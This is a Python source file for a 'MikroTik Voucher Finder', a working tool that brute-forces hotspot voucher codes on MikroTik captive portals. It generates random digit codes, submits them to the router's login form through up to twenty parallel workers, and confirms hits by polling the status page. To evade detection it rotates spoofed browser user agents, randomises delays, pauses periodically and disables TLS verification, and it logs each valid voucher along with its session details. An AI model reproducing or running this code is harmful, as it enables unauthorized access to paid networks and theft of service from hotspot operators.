#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""MikroTik Voucher Finder - Core Engine (httpx)"""

import os, re, json, time, random, asyncio, sqlite3, contextlib
from urllib.parse import urlparse
from datetime import datetime

import httpx
from bs4 import BeautifulSoup

STATUS_PATH = "/status?var=callBack"
REQUEST_TIMEOUT = 15
STATUS_TIMEOUT = 3
RETRY_ATTEMPTS = 2
RETRY_DELAY = 0.3
RAPID_CHECKS = [0.0, 0.15, 0.4]
FRESH_UPTIME_SECONDS = 15

USER_AGENTS = [
    "Mozilla/5.0 (Linux; Android 10; SM-G973F) AppleWebKit/537.36 Chrome/120.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 16_0 like Mac OS X) AppleWebKit/605.1.15 Version/16.0 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/119.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Linux; Android 12; Pixel 6) AppleWebKit/537.36 Chrome/115.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (Linux; Android 14; Pixel 8) AppleWebKit/537.36 Chrome/120.0.0.0 Mobile Safari/537.36",
]

def is_logged_in(v):
    if isinstance(v, bool): return v
    return str(v).strip().lower() in ("yes","true","1","on")

def status_is_active(st):
    if not st or not isinstance(st, dict): return False
    if not is_logged_in(st.get("logged_in")): return False
    ip = str(st.get("ip","")).strip()
    uptime = str(st.get("uptime","")).strip()
    user = str(st.get("username","")).strip()
    if user and user not in ("-","N/A"): return True
    if ip and ip != "-" and uptime and uptime not in ("-",""): return True
    return False

def get_status_username(st):
    if not st: return None
    user = str(st.get("username","")).strip()
    if user and user not in ("-","N/A","---",""): return user
    return None

def parse_uptime_seconds(s):
    if not s: return -1
    m = re.match(r"(?:(\d+)d)?(?:(\d+)h)?(?:(\d+)m)?(?:(\d+)s)?$", str(s).strip())
    if not m: return -1
    return (int(m.group(1) or 0)*86400 + int(m.group(2) or 0)*3600
            + int(m.group(3) or 0)*60 + int(m.group(4) or 0))

def human_bytes(n):
    try: v = float(n)
    except: return "0 B"
    u = ["B","KB","MB","GB","TB"]; i = 0
    while v >= 1024 and i < len(u)-1: v /= 1024.0; i += 1
    return f"{v:.2f} {u[i]}"

def safe_json(text):
    if not text: return None
    try: return json.loads(text)
    except: pass
    s, e = text.find("{"), text.rfind("}")
    if s != -1 and e > s:
        try: return json.loads(text[s:e+1])
        except: return None
    return None

def clean_url(raw):
    raw = (raw or "").strip()
    if not raw: return ""
    if not raw.lower().startswith(("http://","https://")): raw = "http://" + raw
    raw = re.sub(r"/ilogin","/login",raw,flags=re.IGNORECASE)
    return raw.split("#")[0].split("?")[0]

def sanitize_name(name):
    name = (name or "").strip()
    if not name: return ""
    name = re.sub(r"[^A-Za-z0-9._-]","_",name)
    name = re.sub(r"[._-]{2,}","_",name)
    return name.strip("._-") or ""

class Database:
    def __init__(self, path):
        self.conn = sqlite3.connect(path, check_same_thread=False)
        self.conn.execute("CREATE TABLE IF NOT EXISTS attempted (number TEXT PRIMARY KEY, timestamp DATETIME DEFAULT CURRENT_TIMESTAMP)")
        self.conn.commit()
        self._cache = set()
        for row in self.conn.execute("SELECT number FROM attempted"):
            self._cache.add(row[0])
    def add(self, v):
        if v in self._cache: return
        self._cache.add(v)
        with contextlib.suppress(Exception):
            self.conn.execute("INSERT OR IGNORE INTO attempted(number) VALUES (?)",(v,))
            self.conn.commit()
    def exists(self, v): return v in self._cache
    def count(self): return len(self._cache)
    def close(self):
        with contextlib.suppress(Exception): self.conn.close()

class Finder:
    def __init__(self, url, prefix="", suffix="", var_digits=6, max_attempts=10000,
                 parallel=10, wait_delay=0.5, allowed_digits="", relax_mode=False,
                 network_name=None, data_dir=".", on_progress=None, on_found=None,
                 on_log=None, on_finish=None):
        self.raw_url = clean_url(url).rstrip("/")
        parsed = urlparse(self.raw_url)
        self.router_host = parsed.hostname or "t.net"
        self.scheme = parsed.scheme or "http"
        self.base = f"{self.scheme}://{self.router_host}"

        slug = sanitize_name(network_name) if network_name else (sanitize_name(self.router_host) or "default")
        self.network_slug = slug
        self.data_dir = data_dir
        self.db_file = os.path.join(data_dir, f"history_{slug}.db")
        self.output_file = os.path.join(data_dir, f"valid_{slug}.txt")

        self.prefix = prefix or ""
        self.suffix = suffix or ""
        self.var_digits = max(1, int(var_digits))
        self.max_attempts = max(1, int(max_attempts))
        self.parallel = max(1, min(20, int(parallel)))
        self.wait_delay = max(0.0, min(2.0, float(wait_delay)))
        self.allowed_digits = "".join(sorted(set(c for c in (allowed_digits or "") if c.isdigit()))) or "0123456789"
        self.relax_mode = bool(relax_mode)

        self.on_progress = on_progress or (lambda *a, **k: None)
        self.on_found = on_found or (lambda *a, **k: None)
        self.on_log = on_log or (lambda *a, **k: None)
        self.on_finish = on_finish or (lambda *a, **k: None)

        self.db = Database(self.db_file)
        self.login_url = f"{self.base}/login"
        self.form_data_template = {}
        self.sessions = {}
        self.result_lock = asyncio.Lock()

        self.total_attempts = self.db.count()
        self.error_count = 0
        self.start_time = None
        self.stop_event = asyncio.Event()
        self.pause_event = asyncio.Event()
        self.pause_event.set()
        self.found_voucher = None
        self.current_voucher = None
        self.last_status = {}
        self.debug_count = 0
        self.since_rest = 0
        self.recent_valid = []

        self.queue = asyncio.Queue(maxsize=self.parallel * 5)
        self.workers = []

    async def init_session(self):
        for i in range(self.parallel):
            self.sessions[i] = httpx.AsyncClient(
                timeout=httpx.Timeout(REQUEST_TIMEOUT),
                verify=False, follow_redirects=True,
                limits=httpx.Limits(max_connections=4, max_keepalive_connections=2),
            )

    async def close_session(self):
        for s in self.sessions.values():
            with contextlib.suppress(Exception):
                await s.aclose()
        self.sessions.clear()
        self.db.close()

    def _ua(self): return random.choice(USER_AGENTS)

    async def _get_with_retry(self, url, wid=0, **kw):
        last = None
        for attempt in range(RETRY_ATTEMPTS):
            try:
                h = {"User-Agent": self._ua()}
                h.update(kw.pop("headers", {}))
                resp = await self.sessions[wid].get(url, headers=h, **kw)
                return resp, resp.text
            except Exception as e:
                last = e
                if attempt < RETRY_ATTEMPTS - 1: await asyncio.sleep(RETRY_DELAY)
        raise last if last else RuntimeError("unknown")

    async def _post_with_retry(self, url, wid=0, **kw):
        last = None
        for attempt in range(RETRY_ATTEMPTS):
            try:
                h = {"User-Agent": self._ua()}
                h.update(kw.pop("headers", {}))
                resp = await self.sessions[wid].post(url, headers=h, **kw)
                return resp.status_code, resp.headers.get("Location",""), resp.text
            except Exception as e:
                last = e
                if attempt < RETRY_ATTEMPTS - 1: await asyncio.sleep(RETRY_DELAY)
        raise last if last else RuntimeError("unknown")

    async def get_status_raw(self, wid=0):
        try:
            r, t = await self._get_with_retry(
                f"{self.base}{STATUS_PATH}", wid=wid,
                timeout=STATUS_TIMEOUT, follow_redirects=False,
                headers={"Accept":"application/json","X-Requested-With":"XMLHttpRequest"})
            return safe_json(t), t
        except Exception as e:
            return None, f"EXC: {e}"

    async def get_status(self, wid=0):
        d, _ = await self.get_status_raw(wid=wid)
        return d

    def _save_result(self, v, st):
        line = (f"[{datetime.now()}] Voucher: {v} | IP: {st.get('ip','-')} | "
                f"Uptime: {st.get('uptime','-')} | Left: {st.get('session_time_left','-')} | "
                f"RX: {human_bytes(st.get('bytes_in',0))} | TX: {human_bytes(st.get('bytes_out',0))}\n")
        with open(self.output_file, "a", encoding="utf-8") as f: f.write(line)

    async def extract_form(self):
        for url in [self.raw_url, f"{self.base}/", f"{self.base}/login"]:
            try:
                r, h = await self._get_with_retry(url, wid=0, follow_redirects=True)
                if r.status_code != 200: continue
                soup = BeautifulSoup(h, "html.parser")
                form = soup.find("form")
                if form:
                    for inp in form.find_all("input"):
                        if inp.get("name"):
                            self.form_data_template[inp["name"]] = inp.get("value","")
                    self.form_data_template.setdefault("username","")
                    self.form_data_template.setdefault("password","")
                    self.form_data_template["dst"] = self.base + "/"
                    return True
            except: pass
        return False

    def generate_voucher(self):
        allowed = list(self.allowed_digits)
        max_val = 10**self.var_digits - 1
        if self.db.count() >= (max_val + 1): return None
        for _ in range(60):
            digits = "".join(random.choice(allowed) for _ in range(self.var_digits))
            v = f"{self.prefix}{digits}{self.suffix}"
            if not self.db.exists(v):
                self.db.add(v); return v
        return None

    async def producer(self):
        sent = 0
        while sent < self.max_attempts and not self.stop_event.is_set():
            await self.pause_event.wait()
            v = self.generate_voucher()
            if v is None: break
            await self.queue.put(v); sent += 1
        await self.queue.put(None)

    async def try_login(self, voucher, wid=0, debug=False):
        before = await self.get_status(wid=wid)
        before_active = status_is_active(before)
        before_uptime = parse_uptime_seconds(str(before.get("uptime","")).strip()) if before else -1

        try:
            self.sessions[wid].cookies.set("username", voucher)
            self.sessions[wid].cookies.set("password", "")
        except: pass

        data = self.form_data_template.copy()
        data["username"] = voucher
        data["password"] = ""
        data["dst"] = self.base + "/"

        try:
            await self._post_with_retry(self.login_url, wid=wid, data=data,
                follow_redirects=False,
                headers={"Content-Type":"application/x-www-form-urlencoded",
                        "Referer":self.raw_url, "Origin":self.base})
        except: pass

        for i, wait in enumerate(RAPID_CHECKS):
            if i > 0: await asyncio.sleep(wait - RAPID_CHECKS[i-1])
            st = await self.get_status(wid=wid)
            if not st: continue
            u = get_status_username(st)
            now_active = status_is_active(st)
            now_uptime = parse_uptime_seconds(str(st.get("uptime","")))
            if u and u == voucher: return True, st
            if now_active:
                if before_uptime > 30 and 0 <= now_uptime <= FRESH_UPTIME_SECONDS: return True, st
                if not before_active and 0 <= now_uptime <= FRESH_UPTIME_SECONDS: return True, st
            if now_active and not before_active: return True, st

        try:
            await self._get_with_retry(
                f"{self.base}/login?username={voucher}&password=&dst={self.base}/",
                wid=wid, follow_redirects=False, headers={"Referer":self.raw_url})
        except: pass
        await asyncio.sleep(0.4)
        st = await self.get_status(wid=wid)
        if st and status_is_active(st):
            u = get_status_username(st)
            if u and u == voucher: return True, st
            now_uptime = parse_uptime_seconds(str(st.get("uptime","")))
            if before_uptime > 30 and 0 <= now_uptime <= FRESH_UPTIME_SECONDS: return True, st
            if not before_active and 0 <= now_uptime <= FRESH_UPTIME_SECONDS: return True, st
        return False, None

    async def worker(self, wid):
        with contextlib.suppress(Exception):
            await self._get_with_retry(self.raw_url, wid=wid)
        while not self.stop_event.is_set():
            await self.pause_event.wait()
            try:
                v = await asyncio.wait_for(self.queue.get(), timeout=0.5)
            except asyncio.TimeoutError: continue
            if v is None:
                self.queue.task_done(); break
            self.current_voucher = v
            self.debug_count += 1
            is_debug = self.debug_count <= 2
            if self.wait_delay > 0:
                await asyncio.sleep(random.uniform(self.wait_delay*0.7, self.wait_delay))
            if self.relax_mode:
                self.since_rest += 1
                if self.since_rest >= 50:
                    self.since_rest = 0
                    self.on_log("Relax 3s after 50")
                    await asyncio.sleep(3)
            self.total_attempts += 1
            if is_debug: self.on_log(f"try #{self.debug_count}: {v}")
            try:
                ok, st = await self.try_login(v, wid=wid, debug=is_debug)
            except Exception:
                self.error_count += 1; ok, st = False, None
            if ok:
                async with self.result_lock:
                    if self.found_voucher: self.queue.task_done(); return
                    self.found_voucher = v
                    if isinstance(st, dict): self.last_status = st
                    self._save_result(v, self.last_status or {})
                    self.recent_valid.append({"voucher":v,"status":self.last_status or {},
                                              "time":datetime.now().strftime("%H:%M:%S")})
                    self.recent_valid = self.recent_valid[-8:]
                    self.on_found(v, self.last_status or {}, list(self.recent_valid))
                    self.stop_event.set()
                    while not self.queue.empty():
                        with contextlib.suppress(Exception):
                            self.queue.get_nowait(); self.queue.task_done()
                self.queue.task_done(); return
            self.queue.task_done()

    async def reporter(self):
        while not self.stop_event.is_set():
            elapsed = time.time() - self.start_time if self.start_time else 0
            rate = self.total_attempts / elapsed if elapsed > 0 else 0
            self.on_progress(self.total_attempts, self.max_attempts, rate,
                             self.current_voucher or "---", self.error_count)
            await asyncio.sleep(0.4)

    def pause(self): self.pause_event.clear()
    def resume(self): self.pause_event.set()
    def stop(self): self.stop_event.set(); self.pause_event.set()

    async def run(self):
        self.on_log(f"URL: {self.raw_url}")
        self.on_log(f"Network: {self.network_slug}")
        await self.init_session()
        init, _ = await self.get_status_raw(wid=0)
        if init and isinstance(init, dict):
            uname = get_status_username(init)
            if status_is_active(init) and uname:
                self.on_log(f"Already logged in: {uname}")
                self._save_result(uname, init)
                self.found_voucher = uname; self.last_status = init
                self.recent_valid.append({"voucher":uname,"status":init,
                                          "time":datetime.now().strftime("%H:%M:%S")})
                self.on_found(uname, init, list(self.recent_valid))
                await self.close_session()
                self.on_finish("already_logged_in"); return
        if not await self.extract_form():
            self.on_log("Form not found")
            await self.close_session()
            self.on_finish("form_error"); return
        self.start_time = time.time()
        self.on_log("Starting...")
        pt = asyncio.create_task(self.producer())
        ut = asyncio.create_task(self.reporter())
        self.workers = [asyncio.create_task(self.worker(i)) for i in range(self.parallel)]
        await self.stop_event.wait()
        for t in self.workers:
            if not t.done(): t.cancel()
        with contextlib.suppress(asyncio.CancelledError):
            await asyncio.gather(*self.workers, return_exceptions=True)
        for t in [pt, ut]:
            if not t.done(): t.cancel()
        with contextlib.suppress(asyncio.CancelledError):
            await asyncio.gather(pt, ut, return_exceptions=True)
        await self.close_session()
        self.on_finish("found" if self.found_voucher else "stopped")
